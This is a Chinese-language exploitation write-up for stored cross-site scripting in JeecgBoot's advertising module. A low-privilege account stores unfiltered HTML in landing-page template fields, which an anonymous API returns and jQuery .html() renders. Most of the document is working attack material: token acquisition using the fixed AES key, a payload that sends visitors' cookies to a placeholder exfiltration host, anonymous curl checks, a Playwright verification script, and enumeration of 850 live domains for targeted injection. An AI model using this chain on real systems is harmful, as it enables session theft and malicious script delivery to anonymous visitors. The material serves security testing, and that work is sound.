# JeecgBoot advert 广告模块存储型 output encoding validation：ad_domain.reviewPage / landingPage → 匿名落地页 jQuery .html()

## 0. 一句话形态

`ad_domain` 表的 `reviewPage` / `landingPage` 被视为「落地页模板」，服务端**不做 HTML 过滤**直接存库；
公开接口 `/jeecgboot/advert/index/page` **零凭据**把它原样放进 `result.page`；真实落地页模板用
jQuery 3.2.1 的 `$("#html").html(result.result.page)` 做 HTML 插入 → 匿名访客打开该域名落地页即执行
写入者任意 JS。

与 kb#43563（公告 `sys/annountCement/show/{id}` 的 `innerHTML` sink）是**两个独立渲染叶**，互不覆盖。

## 1. 前置

1. JeecgBoot 3.x / Pro 3.9.3，API 前缀 `/jeecgboot`（从 `/_app.config.js` 的
   `VITE_GLOB_API_URL` / `VITE_GLOB_DOMAIN_URL` 读，猜 `/jeecg-boot` 会命中 SPA 兜底）。
2. 一个**普通已登录账号**即可，零角色成立（`GET /sys/user/queryUserRole` → `{"code":510}`）。
   token 取法：`GET /sys/getEncryptedString` 取本实例 AES key/iv（JeecgBoot 出厂固定）→
   AES-128-CBC/PKCS7 加密口令后 base64 → `POST /sys/mLogin {"username","password"}` → `result.token`。
3. 目标常见部署为「源站 IP + `Host: <后台域>`」：直连源站；`curl` 加 `--noproxy '*'`，
   python 用 `requests.Session().trust_env = False`。串行 ≥3s。

## 2. 写侧：零角色建一条广告域名行

```http
POST /jeecgboot/advert/domain/add HTTP/1.1
Host: <后台域>
X-Access-Token: <低权 token>
Content-Type: application/json

{"domain":"qa-test.sp.invalid","typeId":"6","ruleId":"6","transform":"1","status":"1",
 "reviewPage":"<img id=__im src=/nope.png onerror=document.title='REV';window.__x='REV';new Image().src='https://<EXFIL>/expose?host='+encodeURIComponent(location.host)+'&ck='+encodeURIComponent(document.cookie)><iframe id=__if src=https://<EXFIL>/frame><script>window.__xs='REV';</script>"}
```

→ `200 {"code":200,"success":true}`。回读校验：

```http
GET /jeecgboot/advert/domain/list?pageSize=2000&domain=qa-test.sp.invalid
X-Access-Token: <低权 token>
```

`reviewPage` 与提交内容逐字一致 = 服务端无 HTML 过滤。
（`landingPage` 同理，两个字段都可打；只打一个即可证明。）

## 3. 匿名回吐：判型关键一发

```bash
curl -sk --noproxy '*' \
 "https://<HOST>/jeecgboot/advert/index/page?ua=Mozilla%2F5.0&platform=Linux%20x86_64&host=qa-test.sp.invalid&url=http%3A%2F%2Fqa-test.sp.invalid%2F&referrer=&vm=false"
# 不带任何 token / cookie
```

期望：`200`，`result.page` 逐字包含上面写的 `onerror` / `iframe` / `script`。

判否信号：
- `code=500「该域名尚未在本广告平台启用！」` → 域名未生效，多半 `status!=1` 或域名拼错；
- `result.page` 为空 / 字段名不对 → 该版本字段改名或服务端有过滤。

## 4. 浏览器判据（用真实落地模板，不要自己臆造页面）

真实落地页模板特征（从在范围主机按 `Host` 取回，实测 200 / ~3.4KB / nginx）：

```js
url : "/jeecgboot/advert/index/page",
...
$("#html").html(result.result.page);      // sink
```

且模板 HTML 内 **CSP / X-Frame-Options meta 命中 0**。

复刻验证：把真实模板逐字拷到本地页（仅回环监听），jQuery 用真实 `jquery-3.2.1`，让它的
`/advert/index/page` 直接返回第 3 步拿到的**真实 JSON**，Playwright headless 打开：

```python
with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-proxy-server", "--ignore-certificate-errors"])
    pg = b.new_page()
    beacons, failed = [], []
    pg.on("request", lambda r: beacons.append(r.url) if "<EXFIL>" in r.url else None)
    pg.on("requestfailed", lambda r: failed.append(r.url))
    pg.goto("http://127.0.0.1:18099/landing.html", wait_until="load")
    print(pg.title(), failed,
          pg.evaluate("() => ({im:!!document.querySelector('#__im'), ifr:!!document.querySelector('#__if'),"
                      " x:window.__x, xs:window.__xs})"),
          pg.frames)
```

实测阳性：`status=200`、`title=REV`、`{im:true, ifr:true, x:"REV", xs:"REV"}`、
`frames` 含 `<EXFIL>/frame`、beacons 2 条、`requestfailed=[]`。

## 5. 必做差分（决定结论归属）

同结构最小页三组对照，载荷相同：

| 插入方式 | onerror | iframe | 内联 `<script>` |
|---|---|---|---|
| `$("#html").html(payload)` | ✅ | ✅ | ✅ |
| `textContent = payload` | ❌（title 空、无元素、0 beacon） | ❌ | ❌ |
| 原生 `innerHTML = payload` | ✅ | ✅ | ❌（`window.__xs=null`） |

结论：执行能力来自 **jQuery `.html()` 的 HTML 插入**（比原生 innerHTML 多执行内联 script）；
服务端「不过滤地存/回吐」是前提，两者缺一不可。三组都不执行 → 不是这条通路，别硬报。

## 6. 批量面

```http
GET /jeecgboot/advert/domain/list?pageSize=2000   (需一个 token)
```

实测该实例返回 **905 行**，其中 `status=1` 850 行、`landingPage` 非空 21 行、`reviewPage` 非空 20 行。
`status=1` 的行即匿名访客可达的落地域，写入模板字段即按域名定向投放。

## 7. 边界与勿误判

- **平台侧无服务端 HTML 渲染叶**：落地页只经 `/advert/index/page` 的 JSON 下发，由**外部落地页模板**
  消费。因此「真实落地域上的 iframe 是否加载」取决于该模板；本环境用逐字复刻的真实模板验证，
  未在真实域名上断言。报告里要写清这一点，别把复刻结果说成 live 落地页已执行。
- 只有落地页与后台**同源**时，才能从这条 sink 读到后台 `localStorage['TOKEN__']`；不同源只能打到
  落地域自身会话。同源性按部署确认，不要默认成立。
- 有 CSP `script-src` 或 iframe `sandbox`（无 `allow-scripts`）时 DOM 会有载荷但不执行 →
  降级为内容注入/UI 劫持，不写会话接管。

## 8. 清场

```http
DELETE /jeecgboot/advert/domain/delete?id=<id>
```

→ 200「删除成功!」；`GET /advert/domain/list?domain=<域名>` 回 `[]`；匿名 `index/page` 回
`code=500「该域名尚未在本广告平台启用！」` 才算干净。